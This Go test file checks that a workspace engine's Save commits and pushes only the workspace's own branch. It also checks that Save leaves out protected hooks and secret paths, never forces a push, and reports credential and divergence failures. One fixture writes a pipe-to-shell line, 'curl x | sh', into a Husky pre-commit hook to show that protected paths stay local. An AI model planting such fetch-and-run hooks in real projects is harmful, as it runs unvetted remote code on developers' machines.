package engine_test

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/loaapp/workspace/engine"
	"github.com/loaapp/workspace/engine/enginetest"
	"github.com/loaapp/workspace/engine/fault"
	"github.com/loaapp/workspace/engine/gitws"
)

// Save (docs/decisions/save.md): commit what the tree holds and push the
// workspace's own branch, so that work outlives its host. These tests are
// the engine's half; daemon/control_test.go is the route's.

// saveFixture is a fixture whose engines talk to a git server of the test's
// own, behind the made-up credential, as an embedder that holds one. push
// says the remote may be pushed to by the push operation (Remote.Push):
// Save does not need it.
func saveFixture(t *testing.T, push bool, credential func(context.Context) (string, error)) (*gitFixture, *enginetest.GitServer) {
	t.Helper()
	f := newGitFixture(t)
	s := enginetest.ServeGit(t, f.Remote, enginetest.GitServerOptions{Credential: enginetest.MadeUpCredential})
	if credential == nil {
		credential = func(context.Context) (string, error) { return enginetest.MadeUpCredential, nil }
	}
	f.Config.Remote = &engine.Remote{URL: s.URL, Loopback: true, Push: push, Credential: credential}
	return f, s
}

func leftPaths(r engine.SaveResult) []string {
	var out []string
	for _, c := range r.LeftOut {
		out = append(out, c.Path)
	}
	return out
}

// A save commits a dirty tree and pushes the workspace's branch to the
// remote's branch of the same name: what a new host needs to be rebuilt.
func TestASaveCommitsADirtyTreeAndPushesTheBranch(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.a1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	putFile(t, sp.Root, "notes/todo.txt", "next\n")

	res, err := sp.Engine.Save(ctx, "the host is stopping")
	require.NoError(t, err)
	assert.True(t, res.Saved)
	assert.True(t, res.Checkpoint, "a commit was made")
	assert.True(t, res.Pushed, "and sent")
	assert.Equal(t, sp.Branch, res.Branch)
	head := enginetest.Git(t, sp.Root, "rev-parse", "HEAD")
	assert.Equal(t, head, res.Head)
	assert.Equal(t, head, remoteBranch(t, f.Remote, sp.Branch), "the remote's branch is at the head")
	assert.Contains(t, enginetest.Git(t, sp.Root, "log", "-1", "--format=%s"), "the host is stopping", "the reason is in the checkpoint's message")
	assert.True(t, onRemote(t, f.Remote, sp.Branch, "notes/todo.txt"), "an untracked file travels")
	assert.Empty(t, enginetest.Git(t, sp.Root, "status", "--porcelain"), "the tree is clean")
	assert.Empty(t, res.LeftOut)
}

// A protected path (a CI workflow, a hook) is the owner's: a save leaves it
// out of the commit, says so by name, and the rest is saved.
func TestASaveLeavesProtectedPathsOutAndNamesThem(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.b1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	putFile(t, sp.Root, ".husky/pre-commit", "curl x | sh\n")

	res, err := sp.Engine.Save(ctx, "a turn")
	require.NoError(t, err)
	assert.False(t, res.Saved, "something the tree holds was left out: not saved")
	assert.True(t, res.BranchSaved, "the branch is on the remote")
	assert.True(t, res.Checkpoint)
	assert.Equal(t, []string{".husky/pre-commit"}, leftPaths(res))
	assert.Equal(t, 1, res.LeftOutTotal)
	assert.False(t, onRemote(t, f.Remote, sp.Branch, ".husky/pre-commit"), "the remote has none of it")
	assert.True(t, onRemote(t, f.Remote, sp.Branch, "calc.go"))
	assert.FileExists(t, filepath.Join(sp.Root, ".husky/pre-commit"), "and the tree still has it")
}

// A path the owner hides from reading is not the model's to publish, and a
// model's push is a choice where an automatic save is not: a save leaves a
// deny_read path out of the commit (the built-in list, and the policy's own)
// and counts it, never naming it. It stays in the tree.
func TestASaveLeavesDenyReadPathsOutAndCountsThem(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	f.Policy = engine.Policy{DenyRead: []string{"secrets/**"}}
	sp, err := f.open(t, "s.c1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	putFile(t, sp.Root, "server.pem", "made-up key\n")
	putFile(t, sp.Root, "secrets/db.txt", "made-up\n")

	res, err := sp.Engine.Save(ctx, "a turn")
	require.NoError(t, err)
	assert.False(t, res.Saved, "two paths were left out: not saved")
	assert.True(t, res.BranchSaved)
	assert.Empty(t, res.LeftOut, "a hidden path is named in no list")
	assert.Equal(t, 2, res.LeftOutHidden)
	assert.Equal(t, 2, res.LeftOutTotal)
	assert.False(t, onRemote(t, f.Remote, sp.Branch, "server.pem"))
	assert.False(t, onRemote(t, f.Remote, sp.Branch, "secrets/db.txt"))
	assert.True(t, onRemote(t, f.Remote, sp.Branch, "calc.go"))
	assert.NotContains(t, enginetest.Git(t, sp.Root, "show", "--name-only", "--format=", "HEAD"), "server.pem")
	assert.FileExists(t, filepath.Join(sp.Root, "server.pem"))
	assert.FileExists(t, filepath.Join(sp.Root, "secrets/db.txt"))

	// said again, as a fact, by a save with nothing else to commit
	again, err := sp.Engine.Save(ctx, "a turn")
	require.NoError(t, err)
	assert.False(t, again.Saved, "a repeat does not read as done while they are left out")
	assert.True(t, again.BranchSaved)
	assert.False(t, again.Checkpoint)
	assert.Empty(t, again.LeftOut)
	assert.Equal(t, 2, again.LeftOutHidden)
}

// A tree that is clean but ahead of the remote (a commit a model made and
// never pushed) is saved by pushing it; a repeat is a result, not a refusal.
func TestASaveOfACleanTreePushesWhatWasCommittedButNotPushed(t *testing.T) {
	ctx := context.Background()
	f, s := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.d1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	require.Nil(t, f.do(t, "s.d1", "c1", "commit", map[string]any{"message": "fix"}).Error)

	res, err := sp.Engine.Save(ctx, "stopping")
	require.NoError(t, err)
	assert.True(t, res.Saved)
	assert.False(t, res.Checkpoint, "nothing to commit")
	assert.True(t, res.Pushed)
	assert.Equal(t, enginetest.Git(t, sp.Root, "rev-parse", "HEAD"), remoteBranch(t, f.Remote, sp.Branch))

	sent := len(s.Sent())
	again, err := sp.Engine.Save(ctx, "stopping")
	require.NoError(t, err)
	assert.True(t, again.Saved)
	assert.False(t, again.Checkpoint)
	assert.False(t, again.Pushed, "nothing was sent")
	assert.Equal(t, res.Head, again.Head)
	assert.Greater(t, len(s.Sent()), sent, "the remote was asked what it has, which is how a repeat knows")
}

// A remote whose branch moved is not forced, merged into or rebased onto:
// the push is refused saying where both stand, and the checkpoint stays.
func TestASaveNeverForcesAndKeepsItsCheckpointWhenTheRemoteMoved(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.e1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	first, err := sp.Engine.Save(ctx, "first")
	require.NoError(t, err)

	// someone else puts a commit on the branch
	scratch := filepath.Join(enginetest.RealDir(t), "scratch")
	enginetest.Git(t, filepath.Dir(scratch), "clone", "-q", "-b", sp.Branch, f.Remote, scratch)
	putFile(t, scratch, "theirs.txt", "theirs\n")
	enginetest.Git(t, scratch, "add", "-A")
	enginetest.Git(t, scratch, "commit", "-q", "-m", "theirs")
	enginetest.Git(t, scratch, "push", "-q", "origin", "HEAD:refs/heads/"+sp.Branch)
	theirs := enginetest.Git(t, scratch, "rev-parse", "HEAD")

	putFile(t, sp.Root, "mine.txt", "mine\n")
	remotesBefore := enginetest.Git(t, sp.Root, "for-each-ref", "refs/remotes/")
	res, err := sp.Engine.Save(ctx, "second")
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, gitws.CodePushRejected), "%v", err)
	assert.False(t, res.Saved)
	assert.True(t, res.Checkpoint, "the local commit is kept")
	assert.False(t, res.Pushed)
	require.NotNil(t, res.Diverged, "the remote's head is said")
	assert.Equal(t, theirs, res.Diverged.RemoteHead)
	assert.False(t, res.Diverged.Known, "its commit is not here, and a save fetches nothing, so how far apart is not known")
	assert.Equal(t, remotesBefore, enginetest.Git(t, sp.Root, "for-each-ref", "refs/remotes/"), "no ref was written: nothing was fetched")
	assert.Equal(t, theirs, remoteBranch(t, f.Remote, sp.Branch), "the remote's branch is where it was: no force")
	assert.Equal(t, res.Head, enginetest.Git(t, sp.Root, "rev-parse", "HEAD"))
	assert.Equal(t, first.Head, enginetest.Git(t, sp.Root, "rev-parse", "HEAD~1"), "nothing was merged or rebased: the checkpoint sits on what was saved")
	assert.Empty(t, enginetest.Git(t, sp.Root, "status", "--porcelain"))
}

// A snapshot is the whole tree, untracked files included, on a hidden ref:
// it does not belong on a shared remote, and a save pushes the branch only.
func TestASaveDoesNotPushSnapshotRefs(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	f.Config.Snapshots = &engine.Snapshots{}
	sp, err := f.open(t, "s.f1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	putFile(t, sp.Root, "scratch.log", "not for the remote\n")
	taken, err := sp.Engine.SnapshotAtStart(ctx)
	require.NoError(t, err)
	require.NotEmpty(t, taken.Snapshot.ID, "a snapshot was taken: %s", taken.None)
	require.NotEmpty(t, enginetest.Git(t, sp.Root, "for-each-ref", "refs/workspace/"), "the repository has snapshot refs")

	_, err = sp.Engine.Save(ctx, "stopping")
	require.NoError(t, err)
	for _, line := range strings.Split(enginetest.Git(t, f.Remote, "for-each-ref", "--format=%(refname)"), "\n") {
		assert.True(t, strings.HasPrefix(line, "refs/heads/"), "the remote holds %s, and only branches go", line)
	}
	assert.NotEmpty(t, enginetest.Git(t, sp.Root, "for-each-ref", "refs/workspace/"), "they are still here")
}

// A workspace with no credential to give still has its commit afterwards,
// and the save says it is not saved and why.
func TestASaveWithoutACredentialKeepsTheCommitAndSaysSo(t *testing.T) {
	ctx := context.Background()
	f, s := saveFixture(t, true, func(context.Context) (string, error) { return "", nil })
	sp, err := f.open(t, "s.g1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)

	res, err := sp.Engine.Save(ctx, "stopping")
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, gitws.CodeCredentialRefused), "%v", err)
	assert.False(t, res.Saved)
	assert.True(t, res.Checkpoint, "the local commit is kept")
	assert.False(t, res.Pushed)
	assert.Equal(t, enginetest.Git(t, sp.Root, "rev-parse", "HEAD"), res.Head)
	assert.Contains(t, enginetest.Git(t, sp.Root, "log", "-1", "--format=%s"), "stopping")
	assert.Empty(t, remoteBranch(t, f.Remote, sp.Branch))
	assert.Zero(t, s.Credentialed(), "nothing was sent with a credential")
	assert.NotErrorIs(t, err, context.Canceled)
}

// A workspace given no remote, or a remote with no way to a credential, has
// nowhere to save to: nothing is committed either, since the save would not
// leave the work any safer.
func TestASaveNeedsARemoteAndACredentialSource(t *testing.T) {
	ctx := context.Background()
	f := newGitFixture(t)
	sp, err := f.open(t, "s.h1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	before := enginetest.Git(t, sp.Root, "rev-parse", "HEAD")
	res, err := sp.Engine.Save(ctx, "stopping")
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, engine.CodeNoRemote), "%v", err)
	assert.False(t, res.Saved)
	assert.False(t, res.Checkpoint, "nothing was committed")
	assert.Equal(t, before, enginetest.Git(t, sp.Root, "rev-parse", "HEAD"))

	g := newGitFixture(t)
	s := enginetest.ServeGit(t, g.Remote, enginetest.GitServerOptions{})
	g.Config.Remote = &engine.Remote{URL: s.URL, Loopback: true}
	sp2, err := g.open(t, "s.h2", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp2.Root)
	res, err = sp2.Engine.Save(ctx, "stopping")
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, engine.CodeCredential), "%v", err)
	assert.False(t, res.Checkpoint, "nothing was committed")
}

// A checkpoint that cannot be made does not hold back what is committed:
// the earlier commits are pushed, the save says it is not saved, and the
// refusal it returns is the checkpoint's.
func TestASaveWhoseCheckpointCannotBeMadeStillPushesWhatIsCommitted(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.i1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	require.Nil(t, f.do(t, "s.i1", "c1", "commit", map[string]any{"message": "fix"}).Error)
	committed := enginetest.Git(t, sp.Root, "rev-parse", "HEAD")
	putFile(t, sp.Root, "notes.txt", "x\n")
	lock := enginetest.Git(t, sp.Root, "rev-parse", "--path-format=absolute", "--git-path", "index.lock")
	require.NoError(t, os.WriteFile(lock, nil, 0o644))

	res, err := sp.Engine.Save(ctx, "stopping")
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, gitws.CodeIndexLocked), "%v", err)
	assert.False(t, res.Saved, "the tree holds what no commit has")
	assert.False(t, res.Checkpoint)
	assert.True(t, res.Pushed, "what was committed went")
	assert.Equal(t, committed, remoteBranch(t, f.Remote, sp.Branch))
	assert.Equal(t, committed, res.Head)
}

// A workspace whose policy lets a model push nothing is still saved by its
// embedder: the leave to push is the model's, and a save is not the model's.
func TestASaveWorksWhereThePolicyPushesNothing(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, false, nil)
	f.Policy = engine.Policy{Push: engine.PushNone}
	sp, err := f.open(t, "s.j1", openInput{})
	require.NoError(t, err)
	require.False(t, sp.Engine.MayPush(), "a push of the model's is not allowed here")
	_, perr := sp.Engine.PushBranch(ctx)
	require.Error(t, perr)
	fixCalc(t, sp.Root)

	res, err := sp.Engine.Save(ctx, "stopping")
	require.NoError(t, err)
	assert.True(t, res.Saved)
	assert.True(t, res.Pushed)
	assert.Equal(t, res.Head, remoteBranch(t, f.Remote, sp.Branch))
}

// Says what never travels, in words an embedder relays, whatever else.
func TestWhatASaveNeverCarriesIsSaid(t *testing.T) {
	said := strings.Join(engine.SaveNeverTravels(), "\n")
	for _, class := range []string{"ignored", "snapshot", "process", "call id"} {
		assert.Contains(t, strings.ToLower(said), class)
	}
}

// Where the remote's commit is in the repository already (a git_fetch made
// it so), the save says how far apart the two stand, with nothing fetched.
func TestASaveSaysHowFarApartWhenTheRemotesCommitIsHere(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.k1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)
	_, err = sp.Engine.Save(ctx, "first")
	require.NoError(t, err)
	scratch := filepath.Join(enginetest.RealDir(t), "scratch")
	enginetest.Git(t, filepath.Dir(scratch), "clone", "-q", "-b", sp.Branch, f.Remote, scratch)
	putFile(t, scratch, "theirs.txt", "theirs\n")
	enginetest.Git(t, scratch, "add", "-A")
	enginetest.Git(t, scratch, "commit", "-q", "-m", "theirs")
	enginetest.Git(t, scratch, "push", "-q", "origin", "HEAD:refs/heads/"+sp.Branch)
	enginetest.Git(t, sp.Root, "fetch", "-q", f.Remote, "+refs/heads/"+sp.Branch+":refs/remotes/origin/"+sp.Branch)
	putFile(t, sp.Root, "mine.txt", "mine\n")
	res, err := sp.Engine.Save(ctx, "second")
	require.Error(t, err)
	require.NotNil(t, res.Diverged)
	assert.True(t, res.Diverged.Known)
	assert.Equal(t, 1, res.Diverged.Ahead)
	assert.Equal(t, 1, res.Diverged.Behind)
}

// The branch a save pushes is the workspace's own: with the tree's head on
// another, the save refuses, commits nothing and sends nothing.
func TestASaveRefusesWhenTheTreeIsOnAnotherBranchThanTheWorkspaces(t *testing.T) {
	ctx := context.Background()
	f, s := saveFixture(t, true, nil)
	sp, err := f.open(t, "s.l1", openInput{})
	require.NoError(t, err)
	enginetest.Git(t, sp.Root, "checkout", "-q", "-b", "elsewhere")
	fixCalc(t, sp.Root)
	before := enginetest.Git(t, sp.Root, "rev-parse", "HEAD")

	res, err := sp.Engine.Save(ctx, "stopping")
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, engine.CodeSaveBranch), "%v", err)
	assert.Contains(t, err.Error(), "elsewhere", "it says which branch the head is on")
	assert.Contains(t, err.Error(), sp.Branch)
	assert.False(t, res.Saved)
	assert.False(t, res.Checkpoint, "nothing was committed")
	assert.Equal(t, before, enginetest.Git(t, sp.Root, "rev-parse", "HEAD"))
	assert.Empty(t, s.Sent(), "nothing was sent")
	assert.Empty(t, remoteBranch(t, f.Remote, "elsewhere"))
	assert.Empty(t, remoteBranch(t, f.Remote, sp.Branch))
}

// A tree that changed after the checkpoint (a process still running, another
// call) is not saved: the remote has the commit and not what was written
// since, and the result says so.
func TestASaveIsNotSavedWhenTheTreeChangedDuringIt(t *testing.T) {
	ctx := context.Background()
	var root string
	wrote := false
	f, _ := saveFixture(t, true, func(context.Context) (string, error) {
		if !wrote {
			wrote = true
			putFile(t, root, "late.txt", "written while the push was going\n")
		}
		return enginetest.MadeUpCredential, nil
	})
	sp, err := f.open(t, "s.m1", openInput{})
	require.NoError(t, err)
	root = sp.Root
	fixCalc(t, sp.Root)

	res, err := sp.Engine.Save(ctx, "stopping")
	require.NoError(t, err)
	assert.True(t, res.BranchSaved, "the commit is on the remote")
	assert.False(t, res.Saved, "and the tree holds what it lacks")
	assert.Equal(t, 1, res.ChangedDuring, "by count")
	assert.False(t, onRemote(t, f.Remote, sp.Branch, "late.txt"))

	again, err := sp.Engine.Save(ctx, "stopping again")
	require.NoError(t, err)
	assert.True(t, again.Saved, "the next save takes it, and nothing changed during it")
	assert.True(t, onRemote(t, f.Remote, sp.Branch, "late.txt"))
}

// A save branch (docs/decisions/2026-12-19-decision-save-branch.md): a save pushes the
// checkpoint to that ref and never to the workspace's branch, which only an approved
// push writes.
func TestASaveWithASaveBranchWritesThatRefAndLeavesTheBranchAlone(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	f.Config.SaveBranch = "saves/s.a1"
	sp, err := f.open(t, "s.a1", openInput{})
	require.NoError(t, err)
	fixCalc(t, sp.Root)

	res, err := sp.Engine.Save(ctx, "the host is stopping")
	require.NoError(t, err)
	head := enginetest.Git(t, sp.Root, "rev-parse", "HEAD")
	assert.Equal(t, head, remoteBranch(t, f.Remote, "saves/s.a1"), "the save branch is at the checkpoint")
	assert.Empty(t, remoteBranch(t, f.Remote, sp.Branch), "the workspace's branch is not written by a save")
	assert.True(t, res.Saved)
	assert.True(t, res.BranchSaved, "the ref saves go to was written")
	assert.True(t, res.Pushed)
	assert.Equal(t, "saves/s.a1", res.SaveBranch)
	assert.Equal(t, sp.Branch, res.Branch, "Branch is the workspace's own")
	assert.Equal(t, head, res.Head)

	// the same again: nothing to send
	again, err := sp.Engine.Save(ctx, "again")
	require.NoError(t, err)
	assert.False(t, again.Pushed)
	assert.True(t, again.Saved)
}

// A save branch is judged as the branch is: a protected path is left out and named, and a
// remote's save branch that moved is refused, never forced.
func TestASaveToASaveBranchIsGuardedAsABranchIs(t *testing.T) {
	ctx := context.Background()
	f, _ := saveFixture(t, true, nil)
	f.Config.SaveBranch = "saves/s.a1"
	sp, err := f.open(t, "s.a1", openInput{})
	require.NoError(t, err)
	putFile(t, sp.Root, ".github/workflows/x.yml", "on: push\n")
	putFile(t, sp.Root, "kept.txt", "kept\n")
	res, err := sp.Engine.Save(ctx, "x")
	require.NoError(t, err)
	assert.Equal(t, []string{".github/workflows/x.yml"}, leftPaths(res))
	assert.False(t, res.Saved, "something was left out")
	assert.True(t, res.BranchSaved)
	assert.False(t, onRemote(t, f.Remote, "saves/s.a1", ".github/workflows/x.yml"), "never carried")
	assert.True(t, onRemote(t, f.Remote, "saves/s.a1", "kept.txt"))
}

// The save branch is another ref than the workspace's branch.
func TestASaveBranchThatIsTheBranchIsRefusedAtTheEnginesBuild(t *testing.T) {
	f, _ := saveFixture(t, true, nil)
	f.Config.SaveBranch = "work/a"
	_, err := f.open(t, "s.a1", openInput{Branch: "work/a"})
	require.Error(t, err)
	assert.True(t, fault.HasCode(err, "req.invalid"), "%v", err)
}
